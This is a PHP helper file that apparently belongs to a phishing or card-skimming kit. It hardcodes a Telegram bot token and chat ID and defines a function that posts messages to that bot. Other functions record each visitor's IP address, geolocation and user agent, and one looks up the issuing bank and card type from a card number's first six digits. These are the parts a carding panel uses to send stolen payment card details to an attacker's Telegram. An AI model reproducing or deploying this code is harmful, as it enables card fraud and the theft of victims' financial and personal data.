<?php
$botToken = "8528701440:AAGhgnSyPy01jXmNpCNcpkJ2uCZoxtMjFoU";
$chatId   = "5797182775";

/**
 * Send a message to Telegram
 */
function sendTelegram($message, $botToken, $chatId) {
    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";
    $data = [
        'chat_id'    => $chatId,
        'text'       => $message,
        'parse_mode' => 'HTML',
    ];
    
    // Try cURL first (more reliable)
    if (function_exists('curl_init')) {
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, 10);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, true);
        curl_exec($ch);
        $error = curl_error($ch);
        curl_close($ch);
        if ($error) {
            error_log("Telegram cURL error: " . $error);
        }
        return;
    }
    
    // Fallback to file_get_contents
    $options = [
        'http' => [
            'header'  => "Content-type: application/x-www-form-urlencoded\r\n",
            'method'  => 'POST',
            'content' => http_build_query($data),
            'timeout' => 10,
            'ignore_errors' => true,
        ],
    ];
    
    $context  = stream_context_create($options);
    @file_get_contents($url, false, $context);
}

/**
 * Get client IP address
 */
function getClientIP() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        return $_SERVER['HTTP_CLIENT_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        return explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
    }
    return $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
}

/**
 * Get location from IP using ip-api.com
 */
function getLocation($ip) {
    if ($ip === 'Unknown' || $ip === '127.0.0.1' || $ip === '::1') {
        return 'Localhost';
    }
    
    $url = "http://ip-api.com/json/{$ip}?fields=status,country,regionName,city";
    $options = [
        'http' => [
            'method' => 'GET',
            'timeout' => 3,
        ],
    ];
    
    $context = stream_context_create($options);
    $response = @file_get_contents($url, false, $context);
    
    if ($response) {
        $data = json_decode($response, true);
        if ($data && $data['status'] === 'success') {
            return "{$data['city']}, {$data['regionName']}, {$data['country']}";
        }
    }
    
    return 'Unknown';
}

/**
 * Get current timestamp
 */
function getTimestamp() {
    return date('Y-m-d H:i:s');
}

/**
 * Get User-Agent
 */
function getUserAgent() {
    return $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown';
}

/**
 * Get BIN info (bank, scheme, type) from card number
 */
function get_bin_info_simple(string $cc): string {
    $bin = substr(preg_replace('/\D/', '', $cc), 0, 6);
    if (strlen($bin) < 6) return "Invalid BIN";
    
    if (function_exists('curl_init')) {
        $ch = curl_init("https://lookup.binlist.net/" . $bin);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, 5);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, true);
        curl_setopt($ch, CURLOPT_HTTPHEADER, ['Accept: application/json']);
        $response = curl_exec($ch);
        curl_close($ch);
    } else {
        $response = @file_get_contents("https://lookup.binlist.net/" . $bin);
    }
    
    if ($response && ($data = json_decode($response, true))) {
        $scheme = $data['scheme'] ?? '';
        $type = $data['type'] ?? '';
        $bank = $data['bank']['name'] ?? '';
        $country = $data['country']['name'] ?? '';
        return strtoupper("{$scheme} {$type} - {$bank} ({$country})");
    }
    return "Unknown Bank";
}
?>